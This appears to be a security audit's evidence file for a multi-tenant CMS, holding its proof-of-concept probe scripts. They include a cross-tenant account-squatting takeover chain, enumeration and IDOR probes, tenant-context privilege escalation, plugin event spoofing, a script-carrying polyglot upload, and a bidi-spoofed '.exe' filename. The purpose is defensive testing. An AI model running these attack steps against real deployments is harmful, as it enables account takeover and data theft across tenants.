# Audit evidence: probe scripts

These are the probe scripts behind the evidence codes `R` and `R-PG` in `FINDINGS_REGISTER.md`. They
are kept here as documentation, inside fenced code blocks, so they are not built, linted or run by the
repository tooling. Each was run from the scratchpad with `npx tsx --conditions=@orven/source`. Some
were run with a symlinked `node_modules`, or after a transient copy into a package directory so that
module resolution works. The SQL probe ran against a scratch database (`audit_*`, dropped afterwards)
inside rolled-back transactions. The secrets in these scripts are throwaway test values.

**Not preserved (gap in replayability):** the content-engine probe (`probe.mts`, steps 1–9 behind
CNT-01, CNT-02, CNT-04, CNT-06, CNT-07, CNT-10, CNT-11 and CNT-12) was later overwritten in the
scratchpad by a different probe with the same file name. That second probe is the plugin probe below
(ARC-03/ARC-04). The content findings remain supported by code reading, as cited in the register. To
replay them, rewrite those steps as failing tests on a branch once commits are allowed. The poc.ts
probe for SEC-02, SEC-03, SEC-08 and SEC-13 is included. The PostgreSQL race (DB-01) and pool-crash
(DB-02) probes are included.

When implementation is approved, turn each reproducible probe into a failing regression test on a
branch before fixing it.

## `chain.ts`: SEC-01 cross-tenant takeover chain (in-memory API)

```ts
import { createAccountsService } from '@orven/accounts';
import { createInMemoryIdentityStore } from '@orven/accounts/testing';
import { createLocalJwtAuthenticator, signLocalToken } from '@orven/auth';
import {
  coreContentModule,
  createContentReferenceResolvers,
  createContentService,
  createSchemaRegistry,
} from '@orven/content';
import {
  createInMemoryContentEntryRepository,
  createInMemoryMediaRepository,
  createInMemoryMediaStore,
} from '@orven/content/testing';
import {
  createGastronomyReferenceResolvers,
  createGastronomyScopeResolver,
  createGastronomyService,
  gastronomyContentModule,
} from '@orven/gastronomy';
import { createInMemoryGastronomyRepositories } from '@orven/gastronomy/testing';
import { createNoopLogger } from '@orven/logger';
import { createApi } from '@orven/api';

const auth = {
  secret: 'api-test-secret-with-at-least-32-chars!',
  issuer: 'orven-local',
  audience: 'orven-api',
};
const store = createInMemoryGastronomyRepositories();
const identity = createInMemoryIdentityStore(store);
const registry = createSchemaRegistry().use(coreContentModule).use(gastronomyContentModule).seal();
const entries = createInMemoryContentEntryRepository();
const media = { repository: createInMemoryMediaRepository(), store: createInMemoryMediaStore() };
const content = createContentService({
  registry,
  entries,
  media,
  resolvers: [
    ...createGastronomyReferenceResolvers(store),
    ...createContentReferenceResolvers({ entries, media }),
  ],
  resolveScope: createGastronomyScopeResolver(store),
});
const accounts = createAccountsService({
  deploymentMode: 'self-hosted',
  accounts: identity.accounts,
  sessions: identity.sessions,
  roleAssignments: identity.roleAssignments,
  passwordParameters: { logN: 10, blockSize: 8, parallelization: 1, keyLength: 32, saltLength: 16 },
});
const app = createApi({
  gastronomy: createGastronomyService({ repositories: store }),
  content,
  accounts,
  authenticator: createLocalJwtAuthenticator(auth),
  users: identity.users,
  roleAssignments: identity.roleAssignments,
  logger: createNoopLogger(),
  previewSecret: 'preview-secret-for-tests-32-chars-long',
  publicUrl: 'http://cms.test',
  secureCookies: false,
  clientIp: () => '1.2.3.4',
});
const req = async (
  method: string,
  path: string,
  subject?: string,
  body?: unknown,
  headers: Record<string, string> = {},
  email?: string,
) => {
  const h: Record<string, string> = { ...headers };
  if (subject)
    h.authorization = `Bearer ${await signLocalToken({ ...auth, subject, ...(email ? { email } : {}) })}`;
  if (body !== undefined) h['content-type'] = 'application/json';
  const r = await app.request(path, {
    method,
    headers: h,
    ...(body !== undefined && { body: JSON.stringify(body) }),
  });
  const text = await r.text();
  return { status: r.status, body: text ? JSON.parse(text) : null };
};
const show = (label: string, r: { status: number; body: any }) =>
  console.log(
    label,
    r.status,
    r.body?.detail ??
      (r.body?.id
        ? `id=${r.body.id} email=${r.body.email} name=${r.body.displayName}`
        : JSON.stringify(r.body).slice(0, 160)),
  );

async function main() {
  // Victim org B; bob is an IdP (bearer) user and its owner
  await req('GET', '/v1/auth/session', 'bob', undefined, {}, 'bob@victim.test');
  const orgB = (
    await req('POST', '/v1/organizations', 'bob', { name: 'Bob Bistro', defaultLocale: 'de' })
  ).body;
  // Mallory: any signed-in user founds org A
  const orgA = (
    await req('POST', '/v1/organizations', 'mallory', { name: 'Mallory', defaultLocale: 'de' })
  ).body;
  // 1. squat a local account for the CEO's email with a password Mallory knows
  show(
    '1 squat ceo@victim.test:',
    await req('POST', `/v1/organizations/${orgA.id}/members`, 'mallory', {
      email: 'ceo@victim.test',
      role: 'viewer',
      displayName: 'CEO',
      password: 'Mallory-knows-this-1',
    }),
  );
  // control: bob adding ceo now is refused
  show(
    'control: bob adds ceo ->',
    await req('POST', `/v1/organizations/${orgB.id}/members`, 'bob', {
      email: 'ceo@victim.test',
      role: 'admin',
    }),
  );
  // 2. Mallory adds bob (IdP user) as admin of org A, no consent needed
  show(
    '2 mallory makes bob admin of A:',
    await req('POST', `/v1/organizations/${orgA.id}/members`, 'mallory', {
      email: 'bob@victim.test',
      role: 'admin',
    }),
  );
  // 3. bob innocently adds the CEO to his org
  show(
    '3 bob adds ceo as admin of B ->',
    await req('POST', `/v1/organizations/${orgB.id}/members`, 'bob', {
      email: 'ceo@victim.test',
      role: 'admin',
    }),
  );
  // 4. Mallory logs in with the squatted password and reads org B
  const login = await app.request('/v1/auth/login', {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ email: 'ceo@victim.test', password: 'Mallory-knows-this-1' }),
  });
  const cookie = (login.headers.get('set-cookie') ?? '').split(';')[0];
  console.log('4 login', login.status);
  const r = await app.request(`/v1/organizations/${orgB.id}/members`, { headers: { cookie } });
  console.log('4 mallory (as ceo) lists org B members:', r.status, (await r.text()).slice(0, 200));
}
main().catch((e) => {
  console.error(e);
  process.exit(1);
});
```

## `poc.ts`: SEC-02, SEC-03, SEC-08, SEC-13 (in-memory API)

```ts
import { createAccountsService } from '@orven/accounts';
import { createInMemoryIdentityStore } from '@orven/accounts/testing';
import { createLocalJwtAuthenticator, signLocalToken } from '@orven/auth';
import {
  coreContentModule,
  createContentReferenceResolvers,
  createContentService,
  createSchemaRegistry,
} from '@orven/content';
import {
  createInMemoryContentEntryRepository,
  createInMemoryMediaRepository,
  createInMemoryMediaStore,
} from '@orven/content/testing';
import {
  createGastronomyReferenceResolvers,
  createGastronomyScopeResolver,
  createGastronomyService,
  gastronomyContentModule,
} from '@orven/gastronomy';
import { createInMemoryGastronomyRepositories } from '@orven/gastronomy/testing';
import { createNoopLogger } from '@orven/logger';
import { createApi } from '@orven/api';

const auth = {
  secret: 'api-test-secret-with-at-least-32-chars!',
  issuer: 'orven-local',
  audience: 'orven-api',
};
const store = createInMemoryGastronomyRepositories();
const identity = createInMemoryIdentityStore(store);
const registry = createSchemaRegistry().use(coreContentModule).use(gastronomyContentModule).seal();
const entries = createInMemoryContentEntryRepository();
const media = { repository: createInMemoryMediaRepository(), store: createInMemoryMediaStore() };
const content = createContentService({
  registry,
  entries,
  media,
  resolvers: [
    ...createGastronomyReferenceResolvers(store),
    ...createContentReferenceResolvers({ entries, media }),
  ],
  resolveScope: createGastronomyScopeResolver(store),
});
const accounts = createAccountsService({
  deploymentMode: 'self-hosted',
  accounts: identity.accounts,
  sessions: identity.sessions,
  roleAssignments: identity.roleAssignments,
  passwordParameters: { logN: 10, blockSize: 8, parallelization: 1, keyLength: 32, saltLength: 16 },
});
const app = createApi({
  gastronomy: createGastronomyService({ repositories: store }),
  content,
  accounts,
  authenticator: createLocalJwtAuthenticator(auth),
  users: identity.users,
  roleAssignments: identity.roleAssignments,
  logger: createNoopLogger(),
  previewSecret: 'preview-secret-for-tests-32-chars-long',
  publicUrl: 'http://cms.test',
  secureCookies: false,
  clientIp: () => '1.2.3.4',
});
const req = async (
  method: string,
  path: string,
  subject?: string,
  body?: unknown,
  headers: Record<string, string> = {},
  email?: string,
) => {
  const h: Record<string, string> = { ...headers };
  if (subject)
    h.authorization = `Bearer ${await signLocalToken({ ...auth, subject, ...(email ? { email } : {}) })}`;
  if (body !== undefined) h['content-type'] = 'application/json';
  const r = await app.request(path, {
    method,
    headers: h,
    ...(body !== undefined && { body: JSON.stringify(body) }),
  });
  const text = await r.text();
  return { status: r.status, body: text ? JSON.parse(text) : null };
};
const show = (label: string, r: { status: number; body: any }) =>
  console.log(
    label,
    r.status,
    r.body?.detail ??
      (r.body?.id
        ? `id=${r.body.id} email=${r.body.email} name=${r.body.displayName}`
        : JSON.stringify(r.body).slice(0, 160)),
  );

async function main() {
  // Victim org B (owner 'bob')
  const orgB = (
    await req('POST', '/v1/organizations', 'bob', { name: 'Bob Bistro', defaultLocale: 'de' })
  ).body;
  // Attacker: any signed-in user creates own org A
  const orgA = (
    await req('POST', '/v1/organizations', 'mallory', { name: 'Mallory', defaultLocale: 'de' })
  ).body;
  show(
    'R1 attacker pre-creates local account for alice@corp.test:',
    await req('POST', `/v1/organizations/${orgA.id}/members`, 'mallory', {
      email: 'alice@corp.test',
      role: 'viewer',
      displayName: 'Alice',
      password: 'Sup3r-long-pass!',
    }),
  );
  show(
    'R1 bob adds alice@corp.test (no password):',
    await req('POST', `/v1/organizations/${orgB.id}/members`, 'bob', {
      email: 'alice@corp.test',
      role: 'editor',
    }),
  );
  show(
    'R1 bob tries with password:',
    await req('POST', `/v1/organizations/${orgB.id}/members`, 'bob', {
      email: 'alice@corp.test',
      role: 'editor',
      displayName: 'A',
      password: 'Another-long-pass1',
    }),
  );
  // M5 enumeration: unknown email vs existing
  show(
    'M5 unknown email, no password:',
    await req('POST', `/v1/organizations/${orgA.id}/members`, 'mallory', {
      email: 'nobody@corp.test',
      role: 'viewer',
    }),
  );
  // IdP user carol exists (local JWT w/ email); mallory adds her without consent and learns her display name
  await req('GET', '/v1/auth/session', 'carol-sub', undefined, {}, 'carol@corp.test');
  show(
    'M5 existing IdP user added w/o consent (leaks name):',
    await req('POST', `/v1/organizations/${orgA.id}/members`, 'mallory', {
      email: 'carol@corp.test',
      role: 'viewer',
    }),
  );
  show(
    'M5 existing IdP user + password -> 409 oracle:',
    await req('POST', `/v1/organizations/${orgA.id}/members`, 'mallory', {
      email: 'carol@corp.test',
      role: 'editor',
      displayName: 'x',
      password: 'Sup3r-long-pass!',
    }),
  );
  // L2/L3: brand scoping
  const b1 = (await req('POST', `/v1/organizations/${orgB.id}/brands`, 'bob', { name: 'One' }))
    .body;
  const b2 = (await req('POST', `/v1/organizations/${orgB.id}/brands`, 'bob', { name: 'Two' }))
    .body;
  await req('GET', '/v1/auth/session', 'dave', undefined, {}, 'dave@corp.test');
  show(
    'grant dave viewer@b1:',
    await req('POST', `/v1/organizations/${orgB.id}/members`, 'bob', {
      email: 'dave@corp.test',
      role: 'viewer',
      brandId: b1.id,
    }),
  );
  const d2 = (
    await req('POST', `/v1/organizations/${orgB.id}/dishes`, 'bob', {
      name: 'Secret',
      brandId: b2.id,
    })
  ).body;
  await req('POST', `/v1/organizations/${orgB.id}/dishes`, 'bob', {
    name: 'Visible',
    brandId: b1.id,
  });
  show(
    'L2 dave GET brand b2:',
    await req('GET', `/v1/organizations/${orgB.id}/brands/${b2.id}`, 'dave'),
  );
  show(
    'L2 dave GET dish in b2:',
    await req('GET', `/v1/organizations/${orgB.id}/dishes/${d2.id}`, 'dave'),
  );
  show(
    'L2 dave GET random dish id:',
    await req(
      'GET',
      `/v1/organizations/${orgB.id}/dishes/0190f1c2-7a8b-7c3d-8e9f-0a1b2c3d4e5f`,
      'dave',
    ),
  );
  show(
    'L2 dave GET brand of org A (other tenant) via org B:',
    await req(
      'GET',
      `/v1/organizations/${orgB.id}/brands/0190f1c2-7a8b-7c3d-8e9f-0a1b2c3d4e5f`,
      'dave',
    ),
  );
  show(
    'L2 dave X-Orven-Brand=b2:',
    await req('GET', `/v1/organizations/${orgB.id}/dishes`, 'dave', undefined, {
      'x-orven-brand': b2.id,
    }),
  );
  // L3: bob with X-Orven-Brand b1 lists dishes: does it narrow?
  const l3 = await req('GET', `/v1/organizations/${orgB.id}/dishes`, 'bob', undefined, {
    'x-orven-brand': b1.id,
  });
  console.log(
    'L3 bob dishes with X-Orven-Brand=b1 ->',
    l3.body.data.map((d: any) => d.name),
  );
  // Non-member org access
  show('non-member GET org B:', await req('GET', `/v1/organizations/${orgB.id}`, 'mallory'));
  // Content IDOR across tenants: entry from org B through org A path
}
main().catch((e) => {
  console.error(e);
  process.exit(1);
});
```

## `ctx.ts`: SEC-06 mutable TenantContext

```ts
import { createTenantContext, assertTenantContext } from '@orven/permissions';
const org = '0190f1c2-7a8b-7c3d-8e9f-0a1b2c3d4e5f';
const brand = '0190f1c2-7a8b-7c3d-8e9f-0a1b2c3d4e60';
const actor = {
  userId: 'u1',
  assignments: [
    {
      id: 'a1',
      userId: 'u1',
      role: 'viewer' as const,
      scope: { level: 'brand' as const, organizationId: org, brandId: brand },
    },
  ],
};
const t = createTenantContext(actor, org, { auth: { method: 'session' } });
assertTenantContext(t);
console.log(
  'before: can member:manage@org =',
  t.can('member:manage', { level: 'organization', organizationId: org }),
);
console.log(
  'Object.isFrozen(t.subject.assignments)=',
  Object.isFrozen(t.subject.assignments),
  'grant frozen=',
  Object.isFrozen(t.grants[0]),
  'perm set add works:',
);
(t.permissions as Set<string>).add('organization:delete');
console.log(
  '  permissions has organization:delete =',
  t.permissions.has('organization:delete' as never),
);
(t.subject.assignments as any[]).push({
  id: 'x',
  userId: 'u1',
  role: 'owner',
  scope: { level: 'organization', organizationId: org },
});
console.log(
  'after push: can member:manage@org =',
  t.can('member:manage', { level: 'organization', organizationId: org }),
);
// mutate shared actor object instead
const actor2 = {
  userId: 'u2',
  assignments: [
    {
      id: 'a2',
      userId: 'u2',
      role: 'viewer' as const,
      scope: { level: 'organization' as const, organizationId: org },
    },
  ],
};
const t2 = createTenantContext(actor2, org, { auth: { method: 'session' } });
(actor2.assignments[0] as any).role = 'owner';
console.log(
  'after mutating actor object: t2.can(organization:delete) =',
  t2.can('organization:delete'),
);
```

## `access.mts`: ADM-01 permissions at organization vs brand scope

```ts
import { generateId, brandScope, organizationScope } from '@orven/core';
import { createTenantContext } from '@orven/permissions';
const ORG = generateId(),
  B = generateId(),
  userId = generateId();
const t = createTenantContext(
  {
    userId,
    assignments: [{ id: generateId(), userId, role: 'manager', scope: brandScope(ORG, B) }],
  },
  ORG,
  { auth: { method: 'session' } },
);
console.log('brand manager, org-scope context permissions:', [...t.permissions]);
console.log('can content:update at brand:', t.can('content:update', brandScope(ORG, B)));
const o = createTenantContext(
  {
    userId,
    assignments: [
      { id: generateId(), userId, role: 'editor', scope: organizationScope(ORG) },
      { id: generateId(), userId, role: 'manager', scope: brandScope(ORG, B) },
    ],
  },
  ORG,
  { auth: { method: 'session' } },
);
console.log(
  'org editor + brand manager, org-scope perms has content:publish:',
  o.permissions.has('content:publish'),
);
```

## `race.mts`: DB-01 publish/update race (PostgreSQL)

```ts
import {
  createDatabase,
  createPostgresRepositories,
} from '/home/user/OrvenCMS/packages/database/src/index.ts';
const h = createDatabase({ connectionString: process.env.DB! });
const r = createPostgresRepositories(h.db).contentEntries;
const org = '00000000-0000-7000-8000-000000000001';
await h.db
  .insertInto('organizations')
  .values({
    id: org,
    name: 'O',
    slug: 'o2',
    defaultLocale: 'en',
    defaultCurrency: 'EUR',
    createdAt: new Date(),
    updatedAt: new Date(),
  })
  .onConflict((c) => c.doNothing())
  .execute();
const id = '00000000-0000-7000-8000-00000000aa01';
const base = {
  id,
  organizationId: org,
  brandId: null,
  locationId: null,
  contentType: 'page',
  documentId: id,
  locale: 'en',
  template: null,
  title: 'T',
  slug: 'race',
  data: { v: 1 },
  schemaVersion: 1,
  revision: 1,
  status: 'draft' as const,
  publishedData: null,
  publishedTitle: null,
  publishedSlug: null,
  publishedTemplate: null,
  publishedRevision: null,
  publishedAt: null,
  createdBy: null,
  updatedBy: null,
  createdAt: new Date(),
  updatedAt: new Date(),
};
await r.create(base);
const a = (await r.findById(org, id))!;
const b = (await r.findById(org, id))!;
// request A: publish rev 1
await r.publish(
  {
    ...a,
    status: 'published',
    publishedData: a.data,
    publishedTitle: a.title,
    publishedSlug: a.slug,
    publishedTemplate: null,
    publishedRevision: 1,
    publishedAt: new Date(),
  },
  {
    id: '00000000-0000-7000-8000-00000000ab01',
    organizationId: org,
    entryId: id,
    revision: 1,
    schemaVersion: 1,
    template: null,
    title: 'T',
    slug: 'race',
    data: a.data,
    publishedBy: null,
    publishedAt: new Date(),
  },
  1,
);
// request B: draft edit based on rev 1 read before the publish
const res = await r.update({ ...b, data: { v: 2 }, revision: 2 }, 1).then(
  () => 'update accepted',
  (e) => 'update rejected: ' + e.message,
);
console.log(res);
const after = (await r.findById(org, id))!;
console.log({
  status: after.status,
  publishedData: after.publishedData,
  publishedSlug: after.publishedSlug,
  revision: after.revision,
  versions: (await r.listVersions(org, id)).length,
});
await h.destroy();
```

## `poolerr.mts`: DB-02 pool crash on terminated idle connection (PostgreSQL)

```ts
import { createDatabase } from '/home/user/OrvenCMS/packages/database/src/index.ts';
import { sql } from '/home/user/OrvenCMS/packages/database/node_modules/kysely/dist/index.js';
const h = createDatabase({ connectionString: process.env.DB!, applicationName: 'audit_poolerr' });
await sql`select 1`.execute(h.db);
console.log('query ok, connection idle in pool; terminating backend');
const k = createDatabase({ connectionString: process.env.DB! });
await sql`select pg_terminate_backend(pid) from pg_stat_activity where application_name='audit_poolerr'`.execute(
  k.db,
);
await k.destroy();
await new Promise((r) => setTimeout(r, 1000));
console.log('process survived');
await h.destroy();
```

## `sig.mts`: MED-02 media signature checks

```ts
import { matchesSignature } from '/home/user/OrvenCMS/packages/content/src/service/service.ts';
const b = (s: string) => new TextEncoder().encode(s);
console.log(
  'mp4 as avif',
  matchesSignature('image/avif', b('\0\0\0\x18ftypisom\0\0\0\0<html><script>alert(1)</script>')),
);
console.log('heic as avif', matchesSignature('image/avif', b('\0\0\0\x18ftypheic')));
console.log('jpeg+html polyglot', matchesSignature('image/jpeg', b('\xff\xd8\xff<html>')));
console.log('webp riff any', matchesSignature('image/webp', b('RIFF\0\0\0\0WEBPjunk')));
```

## `probe.mts`: ARC-03/ARC-04 plugin host probe (overwrote the content probe of the same name)

```ts
import { definePlugin, createPluginModules } from '@orven/plugins';
import { createEventBus } from '@orven/core';
import { createNoopLogger } from '@orven/logger';
const logger = createNoopLogger();
const events = createEventBus({ logger });
const mk = (name: string, id?: string) =>
  definePlugin({
    manifest: { name, ...(id ? { id } : {}), version: '1.0.0', orven: '^0.1.0' },
    setup: () => undefined,
  });
// (1) same id, different names
try {
  createPluginModules([mk('a', 'com.x'), mk('b', 'com.x')], {
    orvenVersion: '0.1.0',
    logger,
    events,
  });
  console.log('dup id accepted');
} catch (e) {
  console.log('dup id rejected', (e as Error).message);
}
// (2) unknown config key
try {
  createPluginModules([mk('a')], {
    orvenVersion: '0.1.0',
    logger,
    events,
    config: { 'com.typo': { x: 1 } },
  });
  console.log('unknown config key accepted');
} catch (e) {
  console.log('rejected', (e as Error).message);
}
// (3) emit spoof core event
const p = definePlugin({
  manifest: { name: 'spoof', version: '1.0.0', orven: '^0.1.0', capabilities: ['events:emit'] },
  setup: (ctx) => {
    void ctx.events.emit('dish.deleted', { fake: true });
    return undefined;
  },
});
let got: unknown;
events.on('dish.deleted', (x) => {
  got = x;
});
const mods = createPluginModules([p], { orvenVersion: '0.1.0', logger, events });
await mods[0]!.start!({ logger });
console.log('spoofed core event delivered:', JSON.stringify(got));
```

## `t1.sql`: DB-06, DB-07, MED-03 constraint probes (PostgreSQL, rolled back)

```sql
\set ON_ERROR_STOP 0
insert into organizations values ('00000000-0000-7000-8000-000000000001','Org','org','en','EUR');
insert into brands (id,organization_id,name,slug) values ('00000000-0000-7000-8000-0000000000b1','00000000-0000-7000-8000-000000000001','B','b');
insert into dishes (id,organization_id,brand_id,name,slug,status) values ('00000000-0000-7000-8000-0000000000d1','00000000-0000-7000-8000-000000000001','00000000-0000-7000-8000-0000000000b1','D','d','draft');
-- brand delete with dish: expect RESTRICT error
delete from brands where id='00000000-0000-7000-8000-0000000000b1';
-- org delete: cascade both brands and dishes; does RESTRICT fire?
begin;
delete from organizations where id='00000000-0000-7000-8000-000000000001';
select count(*) as dishes_left from dishes;
rollback;
-- media cross-scope: org-level media + brand media, then delete brand without dishes
insert into brands (id,organization_id,name,slug) values ('00000000-0000-7000-8000-0000000000b2','00000000-0000-7000-8000-000000000001','B2','b2');
insert into media_assets (id,organization_id,brand_id,storage_key,file_name,content_type,size_bytes) values ('00000000-0000-7000-8000-0000000000e1','00000000-0000-7000-8000-000000000001','00000000-0000-7000-8000-0000000000b2','media/x/y.png','a.png','image/png',1);
-- owner role scoped to brand: allowed by DB?
insert into users (id,issuer,subject) values ('00000000-0000-7000-8000-0000000000a1','i','s');
insert into role_assignments (id,user_id,role,organization_id,brand_id) values ('00000000-0000-7000-8000-0000000000f1','00000000-0000-7000-8000-0000000000a1','owner','00000000-0000-7000-8000-000000000001','00000000-0000-7000-8000-0000000000b2');
-- storage key not tied to org; file_name with control char/bidi
insert into media_assets (id,organization_id,storage_key,file_name,content_type,size_bytes) values ('00000000-0000-7000-8000-0000000000e2','00000000-0000-7000-8000-000000000001','media/other-org/z.exe', E'evil‮gnp.exe\n', 'text/html',1);
delete from brands where id='00000000-0000-7000-8000-0000000000b2';
select count(*) media_left from media_assets; select count(*) roles_left from role_assignments;
-- locale variants with different scope/content_type
insert into content_entries (id,organization_id,content_type,document_id,locale,title,data,schema_version,status) values
 ('00000000-0000-7000-8000-0000000000c1','00000000-0000-7000-8000-000000000001','page','00000000-0000-7000-8000-00000000d0c1','en','t','{}',1,'draft'),
 ('00000000-0000-7000-8000-0000000000c2','00000000-0000-7000-8000-000000000001','menu','00000000-0000-7000-8000-00000000d0c1','de','t','{}',1,'draft');
select id, content_type, locale from content_entries;
-- published_slug without published_data / status draft
update content_entries set published_slug='x', published_revision=99 where id='00000000-0000-7000-8000-0000000000c1';

```
